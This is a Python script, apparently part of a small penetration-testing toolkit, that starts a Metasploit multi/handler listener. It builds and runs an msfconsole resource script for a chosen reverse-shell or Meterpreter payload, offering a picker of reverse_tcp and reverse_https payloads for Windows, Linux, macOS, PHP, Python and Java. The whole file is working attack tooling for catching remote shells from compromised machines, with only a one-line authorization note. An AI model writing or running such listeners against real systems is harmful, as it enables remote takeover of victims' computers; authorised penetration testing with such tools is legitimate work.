#!/usr/bin/env python3
"""
handler.py — Start a Metasploit multi/handler.

Works three ways, in this order of precedence:
  1. CLI flags            -p <payload> --lhost <ip> --lport <port>
  2. Saved settings       .last_payload.json (written by payload_gen.py)
  3. Interactive prompts   for anything still missing

So it NO LONGER depends on payload_gen.py — you can start a handler on its own.
It writes a small msfconsole resource script and launches msfconsole with it, so
when the payload fires the session opens right there (sysinfo, shell, etc).

Usage:
    python3 handler.py                         # saved settings, else ask
    python3 handler.py -p windows/x64/meterpreter/reverse_tcp --lhost 10.10.10.1 --lport 4444
    python3 handler.py --show                  # print the resource script, don't launch
    python3 handler.py --no-prompt             # fail (don't ask) if something is missing

Legal note: only catch sessions from systems you own or are authorized to test.
"""

import os
import sys
import json
import shutil
import socket
import tempfile
import subprocess

SETTINGS_FILE = ".last_payload.json"

# A short, curated list for the interactive picker (type a number). You can
# always pass any payload string directly with -p instead.
COMMON_PAYLOADS = [
    "windows/x64/meterpreter/reverse_tcp",
    "windows/x64/meterpreter/reverse_https",
    "windows/meterpreter/reverse_tcp",          # x86
    "linux/x64/meterpreter/reverse_tcp",
    "linux/x86/meterpreter/reverse_tcp",
    "linux/x86/shell_reverse_tcp",
    "osx/x64/meterpreter/reverse_tcp",
    "php/meterpreter/reverse_tcp",
    "python/meterpreter/reverse_tcp",
    "java/jsp_shell_reverse_tcp",
    "generic/shell_reverse_tcp",
]


# ---------------------------------------------------------------------------
# Small helpers
# ---------------------------------------------------------------------------
def guess_local_ip():
    """Best-effort LAN IP, to suggest as LHOST. Returns None on failure."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))   # no packet sent; just picks the route
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return None


def load_settings():
    """Loads saved payload settings, or returns {} if none exist.

    Unlike before, a missing file is NOT fatal — CLI flags or interactive
    prompts can supply everything instead.
    """
    if not os.path.exists(SETTINGS_FILE):
        return {}
    try:
        with open(SETTINGS_FILE) as f:
            return json.load(f)
    except (json.JSONDecodeError, OSError):
        print(f"[!] Ignoring unreadable {SETTINGS_FILE}.")
        return {}


def parse_args(settings):
    """Merges CLI flags over saved settings. Does NOT exit on missing values —
    main() fills gaps interactively. Returns (payload, lhost, lport, flags)."""
    payload = settings.get("payload")
    lhost = settings.get("lhost")
    lport = settings.get("lport")
    show_only = False
    no_prompt = False

    args = sys.argv[1:]
    i = 0
    while i < len(args):
        a = args[i]
        if a == "--show":
            show_only = True
        elif a == "--no-prompt":
            no_prompt = True
        elif a in ("-p", "--payload") and i + 1 < len(args):
            payload = args[i + 1]; i += 1
        elif a == "--lhost" and i + 1 < len(args):
            lhost = args[i + 1]; i += 1
        elif a == "--lport" and i + 1 < len(args):
            lport = args[i + 1]; i += 1
        else:
            sys.exit(f"[!] Unknown or incomplete argument: {a}")
        i += 1

    return payload, lhost, lport, {"show_only": show_only, "no_prompt": no_prompt}


# ---------------------------------------------------------------------------
# Interactive fill-in for anything still missing
# ---------------------------------------------------------------------------
def pick_payload():
    """Numbered picker, or type a custom payload string."""
    print("\nPayload:")
    for i, p in enumerate(COMMON_PAYLOADS, 1):
        print(f"  {i:>2}) {p}")
    print("   (or paste any payload string)")
    while True:
        raw = input("Choose [number or payload]: ").strip()
        if raw.isdigit() and 1 <= int(raw) <= len(COMMON_PAYLOADS):
            return COMMON_PAYLOADS[int(raw) - 1]
        if "/" in raw:                 # looks like a payload string
            return raw
        print("  [!] Enter a number from the list, or a full payload string.")


def ask_lhost():
    local = guess_local_ip()
    hint = f" [{local}]" if local else ""
    while True:
        raw = input(f"LHOST (your listener IP){hint}: ").strip()
        if not raw and local:
            return local
        if raw:
            return raw
        print("  [!] LHOST is required.")


def ask_lport(default=4444):
    while True:
        raw = input(f"LPORT [{default}]: ").strip()
        if not raw:
            return default
        if raw.isdigit() and 1 <= int(raw) <= 65535:
            return int(raw)
        print("  [!] Enter a port between 1 and 65535.")


def fill_missing(payload, lhost, lport, no_prompt):
    """Prompts only for the fields that are still empty."""
    if no_prompt:
        missing = [n for n, v in (("payload", payload), ("LHOST", lhost),
                                  ("LPORT", lport)) if not v]
        if missing:
            sys.exit(f"[!] Missing {', '.join(missing)} and --no-prompt is set.\n"
                     f"    Pass -p/--lhost/--lport, or run payload_gen.py first.")
        return payload, lhost, lport

    if not payload:
        payload = pick_payload()
    if not lhost:
        lhost = ask_lhost()
    if not lport:
        lport = ask_lport()
    return payload, lhost, lport


# ---------------------------------------------------------------------------
# Resource script + launch
# ---------------------------------------------------------------------------
def build_rc(payload, lhost, lport):
    """Writes a resource script that sets up and starts the handler."""
    rc = (
        "use exploit/multi/handler\n"
        f"set PAYLOAD {payload}\n"
        f"set LHOST {lhost}\n"
        f"set LPORT {lport}\n"
        "set ExitOnSession false\n"   # keep listening after a session opens
        "run -j\n"                      # run as a background job
    )
    fd, path = tempfile.mkstemp(suffix=".rc", prefix="handler_")
    with os.fdopen(fd, "w") as f:
        f.write(rc)
    return path, rc


def main():
    if not shutil.which("msfconsole"):
        sys.exit("[!] msfconsole not found in PATH. Is Metasploit installed?")

    settings = load_settings()
    payload, lhost, lport, flags = parse_args(settings)
    payload, lhost, lport = fill_missing(payload, lhost, lport, flags["no_prompt"])

    rc_path, rc_text = build_rc(payload, lhost, lport)

    print("=" * 52)
    print("  Metasploit handler")
    print("=" * 52)
    print(f"  payload   {payload}")
    print(f"  LHOST     {lhost}")
    print(f"  LPORT     {lport}")
    print("-" * 52)
    print("Resource script:")
    for line in rc_text.strip().splitlines():
        print(f"  {line}")
    print("-" * 52)

    if flags["show_only"]:
        print(f"[*] --show only. Resource script left at: {rc_path}")
        return

    print("[*] Launching msfconsole with the handler ...")
    print("    (the session will open here when the payload runs;")
    print("     use 'sessions -i <id>' to interact, Ctrl+C / 'exit' to quit)\n")

    try:
        # Hand over the terminal to msfconsole — it runs interactively.
        subprocess.run(["msfconsole", "-q", "-r", rc_path])
    finally:
        # Clean up the temp resource script when msfconsole exits.
        if os.path.exists(rc_path):
            os.remove(rc_path)


if __name__ == "__main__":
    main()
